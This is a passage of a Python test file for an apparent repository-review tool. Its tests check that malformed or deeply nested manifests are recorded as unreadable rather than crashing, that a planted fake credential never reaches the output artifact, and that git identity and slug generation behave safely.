    assert result.entrypoints["unreadable"] == []


def test_a_malformed_marketplace_manifest_is_recorded_not_silent(tmp_path: Path) -> None:
    """`_read_manifest`'s rule, extended to the third manifest.

    Absent and malformed are different facts and only the first means there was
    nothing to read. Each row is a shape that declares nothing usable, and each
    has to say so rather than produce the same empty `declared` as a target that
    ships no marketplace at all.
    """
    for body, expected in (
        ('{"plugins": 5}', "`plugins` is int"),
        ('{"plugins": ["x"]}', "`plugins[0]` is str"),
        ('{"plugins": [{"name": "p", "skills": 5}]}', "`plugins[0].skills` is int"),
    ):
        (tmp_path / ".claude-plugin").mkdir(exist_ok=True)
        (tmp_path / ".claude-plugin" / "marketplace.json").write_text(body, encoding="utf-8")
        result = recon(tmp_path)
        assert any(expected in item for item in result.entrypoints["unreadable"]), (
            f"{body} produced {result.entrypoints['unreadable']}, which does not name "
            f"{expected!r} — a malformed manifest read as an absent one is the collapse "
            "_read_manifest's docstring is about"
        )


def test_no_credential_reaches_a_declared_entry_point(tmp_path: Path) -> None:
    """**G-3, found by sweeping for the class rather than fixing the site.**

    The owner reported `closure.json` carrying a credential in a reference. The
    sweep that followed planted a marker in every position target text reaches
    an artifact from, and this is the second one it found: a declaration is
    composed from target text too, so a secret inside a `[project.scripts]`
    target or a `bin` entry reached `recon.json` verbatim.

    The secret is built here rather than committed, for the reason `gitleaks`
    exempts only `tests/fixtures/` — an exemption is a place a scanner has been
    told not to look, not a place to put credentials.

    Asserted over the whole serialised artifact, not over the field: the defect
    was a field nobody had checked, so naming one field would repeat the mistake
    that produced it.
    """
    secret = "ab12cd34" * 5
    (tmp_path / "pyproject.toml").write_text(
        f'[project.scripts]\ndemo = "demo.{secret}:main"\n', encoding="utf-8"
    )
    (tmp_path / "package.json").write_text(
        f'{{"bin": {{"demo": "./{secret}.js"}}}}', encoding="utf-8"
    )
    assert secret not in to_json(recon(tmp_path))


@pytest.mark.parametrize(
    ("name", "body", "reason"),
    [
        # Two bytes, valid JSON, and a list has no `.get` — exit 3 until M4's review.
        ("package.json", b"[]", "top level is list"),
        # Valid TOML whose `project` is a string: the same shape one key down.
        # This row expected *no* gap until the second review — the test was
        # pinning the silent case, and asserted it as correct.
        ("pyproject.toml", b'project = "x"\n', "`project` is str"),
        ("pyproject.toml", b'[project]\nscripts = "x"\n', "`scripts` is str"),
        # A declared `bin` of any other shape declares nothing readable.
        ("package.json", b'{"bin": 5}', "`bin` is int"),
        # Both decoders recurse; RecursionError is not a decode error.
        ("package.json", b"[" * 200_000 + b"]" * 200_000, "RecursionError"),
        ("pyproject.toml", b"a = " + b"[" * 200_000 + b"]" * 200_000 + b"\n", "RecursionError"),
        # Raised out of `read_text` before the decoder ran, and ended the whole
        # run with exit 2 over one metadata file.
        ("package.json", b'{"bin": "\xff\xfe"}', "UnicodeDecodeError"),
    ],
)
def test_no_manifest_shape_ends_the_run(
    tmp_path: Path, name: str, body: bytes, reason: str
) -> None:
    """Found while fixing M4's review finding, and older than M4: `recon` runs
    inside every subcommand's `_prepare`, so each of these ended `sweep`,
    `surfaces` and `structure` too. Measured at exit 3 for four of them.

    Each one must complete, declare nothing, and say so — in `coverage_gaps`
    and in `entrypoints.unreadable`, which the exit code keys on. **Including
    the shapes one key down.** This docstring said the `project = "x"` case
    "parses fine and simply declares no scripts, so it adds no gap line", and
    the second review showed that was the bug stated as the rule: a key present
    with the wrong shape is not a key that is absent, and treating it as absent
    gave exit 0 one level below a uniform exit 2.
    """
    (tmp_path / name).write_bytes(body)
    result = recon(tmp_path)
    assert result.entrypoints["declared"] == []
    gaps = [gap for gap in result.coverage_gaps if "a manifest that could not be parsed" in gap]
    [line] = gaps
    assert name in line and reason in line
    # In the artifact as well as in prose: the exit code keys on this field.
    [recorded] = result.entrypoints["unreadable"]
    assert recorded.startswith(name)


def test_an_absent_key_is_not_a_malformed_one(tmp_path: Path) -> None:
    """The control for the rows above: a manifest with no `[project]` table,
    or no `bin`, declares nothing and is *read* — no gap, no unreadable entry.
    Without this, recording every missing key would make an ordinary
    `pyproject.toml` exit 2."""
    (tmp_path / "pyproject.toml").write_text("[tool.ruff]\nline-length = 100\n", "utf-8")
    (tmp_path / "package.json").write_text('{"name": "x"}', "utf-8")
    result = recon(tmp_path)
    assert result.entrypoints["unreadable"] == []
    assert not [gap for gap in result.coverage_gaps if "could not be parsed" in gap]


def test_a_malformed_manifest_does_not_crash_the_run(tmp_path: Path) -> None:
    """A target's manifest is untrusted input like everything else in it. An
    unparseable one means "no declared entry points found", not a traceback —
    the tool has to survive reviewing a broken artifact."""
    (tmp_path / "pyproject.toml").write_text("[project.scripts\nbroken", encoding="utf-8")
    assert recon(tmp_path).entrypoints["declared"] == []


def test_git_identity_reads_a_real_checkout() -> None:
    """This repository is one, so the assertion has a real subject."""
    source, sha = git_identity(ROOT)
    assert source == "git"
    assert sha is not None
    assert len(sha) == 40


def test_git_identity_degrades_rather_than_guesses(tmp_path: Path) -> None:
    """A tree that is not a checkout yields a true statement instead of an
    inferred version. `version` becomes part of the workspace path, and a
    fabricated one splits a single target's history across two directories
    that never reconcile."""
    assert git_identity(tmp_path) == ("directory", None)
    result = recon(tmp_path)
    assert result.target["version"] == "unversioned"
    assert result.target["sha"] is None


def test_git_identity_does_not_follow_a_worktree_pointer(tmp_path: Path) -> None:
    """`.git` as a file points outside the target. P9 makes leaving the tree a
    question rather than a path to chase silently."""
    (tmp_path / ".git").write_text("gitdir: /elsewhere/.git/worktrees/x\n", encoding="utf-8")
    assert git_identity(tmp_path) == ("directory", None)


def test_slug_is_stable_across_unicode_forms() -> None:
    """The slug is a directory name in the workspace, so it must be the same
    string whether the filesystem handed back NFC or NFD.

    Both inputs are built with `unicodedata` rather than typed as literals. A
    source file holds exactly one normalisation, so a literal-versus-literal
    comparison here would compare a string to itself and pass no matter what
    `slug` did — which is precisely the defect the assertion is about.
    """
    composed = unicodedata.normalize("NFC", "Caf\u00e9 Project")
    decomposed = unicodedata.normalize("NFD", "Caf\u00e9 Project")
    assert composed != decomposed
    assert slug(composed) == slug(decomposed) == "cafe-project"


def test_slug_collapses_and_trims_separators() -> None:
    assert slug("My Target!!") == "my-target"
    assert slug("...") == "target"
